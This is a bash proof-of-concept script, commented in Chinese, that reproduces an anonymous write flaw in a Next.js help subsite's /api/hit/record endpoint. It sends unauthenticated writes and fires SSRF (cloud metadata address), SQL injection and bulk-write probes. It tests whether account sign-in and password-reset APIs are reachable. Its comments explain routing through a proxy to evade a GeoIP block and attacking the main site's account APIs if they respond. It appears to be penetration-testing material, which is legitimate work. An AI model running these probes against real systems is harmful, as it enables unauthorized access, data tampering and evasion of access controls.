#!/usr/bin/env bash
# Next.js 备份/帮助子站 POST /api/hit/record 匿名可写 —— 复现 + 隔离性验证
# 用法: bash nextjs_hit_record_unauth_write.sh https://help.example.com [http://proxy:port]
set -u
T="${1:?用法: $0 https://help.<域> [proxy]}"; T="${T%/}"
P="${2:-}"
PX=(); [ -n "$P" ] && PX=(-x "$P")
H=$(echo "$T" | sed -E 's#^https?://##; s#/.*$##')
MARK="MARKER-$(date +%s)-$RANDOM"

echo "=== 0) 前置：GeoIP 围栏自检（直连被 307 到 /BLOCKIP/index.html 就要换允许区域出口或代理） ==="
curl -sk "${PX[@]}" -o /dev/null -w 'GET /  -> %{http_code} %{size_download}B\n' "$T/" || true

echo "=== 1) 匿名写入（无 Cookie / 无 Token / 无 session） ==="
curl -sk "${PX[@]}" -D- -o body1.json \
  -H "Host: $H" -H 'Content-Type: application/json' \
  -X POST "$T/api/hit/record" \
  --data "{\"results\":[{\"domain\":\"https://m.$MARK.example\",\"elapsedMs\":12,\"httpStatus\":200,\"responseHeaders\":{},\"requestId\":\"$MARK\"}]}"
cat body1.json; echo
# 判据: HTTP/2 200 + {"ok":true}

echo "=== 2) 对照：空 results（必须与第1步不同，证明真的消费 body 而非统一返回 200） ==="
curl -sk "${PX[@]}" -H 'Content-Type: application/json' -X POST "$T/api/hit/record" --data '{"results":[]}'; echo
# 判据: {"ok":true,"recorded":false,"attempted":0}

echo "=== 3) 阴性对照：SSRF / SQLi / 批量（都应只剩 {\"ok\":true}，不得有外带和报错） ==="
curl -sk "${PX[@]}" -H 'Content-Type: application/json' -X POST "$T/api/hit/record" \
  --data '{"results":[{"domain":"http://169.254.169.254/latest/meta-data/","requestId":"ssrf"}]}'; echo
curl -sk "${PX[@]}" -H 'Content-Type: application/json' -X POST "$T/api/hit/record" \
  --data '{"results":[{"domain":"t1'"'"'"`-- -","requestId":"sqli"}]}'; echo
BULK=$(python3 - <<'PY'
import json
print(json.dumps({"results":[{"domain":"https://b%d.example"%i,"elapsedMs":1,"httpStatus":200,"responseHeaders":{},"requestId":"B%d"%i} for i in range(200)]}))
PY
)
curl -sk "${PX[@]}" -o /dev/null -w 'bulk200 -> %{http_code} %{time_total}s\n' \
  -H 'Content-Type: application/json' -X POST "$T/api/hit/record" --data "$BULK"

echo "=== 4) 隔离验证：主站账号类匿名接口在备份站是否 404（决定「共享账号库」假设是否成立） ==="
for p in /api/Site/ExistsUserName/1 /api/Site/SignInV2/1 /api/Site/ForgetPwdV2/1 /api/Site/GetPromotionList; do
  curl -sk "${PX[@]}" -o /dev/null -w "$p -> %{http_code} %{size_download}B\n" \
    -H 'Content-Type: application/json' -X POST "$T$p" --data '{}'
done
# 判据: 全部 404 且 size 相同（Next App Router 404 页，本例 7737B）=> 备份站与主站账号库隔离，此路死

echo "=== 5) 是否有 server action 旁路（可选，需已落盘 chunk） ==="
# grep -c '\$ACTION_' chunks/*.js   # 全 0 表示无 server action 可打

# ---- 失败时的常见原因 ----
# · 307 到 /BLOCKIP/index.html：GeoIP 围栏，必须换允许地域出口或可用代理（本例唯一通道是 SG 代理）
# · 404 而不是 200：不是 Next App Router 应用 / 该站没有这版埋点 / 路径改了（去 chunks 里 grep 'hit/record'）
# · 第2步与第1步返回完全相同：说明前面有统一网关，你的写入没进业务，别当成本漏洞
# · 命中第4步 200：那说明备份站真的挂了主站 API，直接转去打主站账号类接口（另开 finding，别与本条合并）